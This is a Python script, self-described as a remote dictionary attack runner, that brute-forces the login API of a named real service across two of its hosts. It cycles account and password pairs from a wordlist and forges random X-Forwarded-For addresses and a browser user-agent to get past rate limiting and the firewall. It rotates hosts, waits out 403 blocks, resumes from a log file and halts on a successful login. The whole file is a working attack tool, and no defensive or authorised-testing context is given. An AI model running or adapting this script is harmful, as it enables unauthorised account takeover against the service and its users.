#!/usr/bin/env python3
"""Remote dictionary attack runner (run on jump host)."""
import requests, random, time, json, sys, threading, os
from concurrent.futures import ThreadPoolExecutor

stop = threading.Event()
lock = threading.Lock()
_local = threading.local()
stats = {"n":0, "ok":0, "waf":0}

HOSTS = ["https://api.apifox.com", "https://api.apifox.cn"]

def get_session():
    if not hasattr(_local, "s"):
        s = requests.Session(); s.trust_env = True
        _local.s = s
    return _local.s

def xff():
    return "%d.%d.%d.%d" % (random.randint(1,223), random.randint(0,255), random.randint(0,255), random.randint(1,254))

def attempt(account, password, host):
    s = get_session()
    url = host + "/api/v1/system/user-login"
    try:
        r = s.post(url, json={"username":account,"password":password,"type":"account"},
                   headers={"Content-Type":"application/json","X-Forwarded-For":xff(),
                            "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36"},
                   timeout=25)
        return r.status_code, r.text
    except Exception as e:
        return None, "EXC:"+str(e)[:100]

def main():
    accounts = sys.argv[1].split(",")
    dictfile = sys.argv[2]
    start=int(sys.argv[3]); end=int(sys.argv[4]); outfile=sys.argv[5]
    workers=int(sys.argv[6]) if len(sys.argv)>6 else 8
    pwds = open(dictfile).read().splitlines()[start:end]
    done=set()
    if os.path.exists(outfile):
        for line in open(outfile):
            try:
                j=json.loads(line); done.add((j["a"],j["p"]))
            except: pass
    tasks=[(a,p) for a in accounts for p in pwds if (a,p) not in done]
    f=open(outfile,"a")
    print("TASKS",len(tasks),"workers",workers,flush=True)
    t0=time.time(); idx=[0]

    def work(t):
        if stop.is_set(): return
        a,p=t
        for tries in range(4):
            if stop.is_set(): return
            host=HOSTS[(idx[0]+tries)%len(HOSTS)]
            sc, body = attempt(a,p,host)
            ec=None
            if body.startswith("{"):
                try: ec=json.loads(body).get("errorCode")
                except: pass
            with lock:
                idx[0]+=1; stats["n"]+=1
                if sc==403 or "forbidden" in body[:20]:
                    stats["waf"]+=1
                f.write(json.dumps({"a":a,"p":p,"s":sc,"ec":ec,"b":body[:300]})+"\n"); f.flush()
            if sc==200 or (ec not in (None,"401001","401007")) or (sc not in (200,401,403,400,None)):
                stop.set()
                print("!!! HIT",a,p,sc,ec,body[:400],flush=True)
                return
            if sc==403:
                time.sleep(30+tries*20)
                continue
            return
        return

    try:
        with ThreadPoolExecutor(max_workers=workers) as ex:
            futs=[ex.submit(work,t) for t in tasks]
            last=0
            while futs:
                d,_=__import__("concurrent.futures",fromlist=["wait"]).wait(futs, timeout=30)
                futs=[x for x in futs if not x.done()]
                with lock:
                    n=stats["n"]
                if idx[0]-last>=300:
                    el=time.time()-t0
                    print("progress %d/%d %.0fs %.1f/s waf=%d"%(idx[0],len(tasks),el,idx[0]/max(el,.1),stats["waf"]),flush=True)
                    last=idx[0]
                # quick abort if everything is WAF blocked
                if stats["waf"]>0 and stats["waf"]==stats["n"] and stats["n"]>=40:
                    print("ALL_WAF",flush=True); break
                if stop.is_set(): break
    finally:
        f.close()
        print("DONE",stats,"elapsed %.0fs"%(time.time()-t0),"stop",stop.is_set(),flush=True)

if __name__=="__main__":
    main()
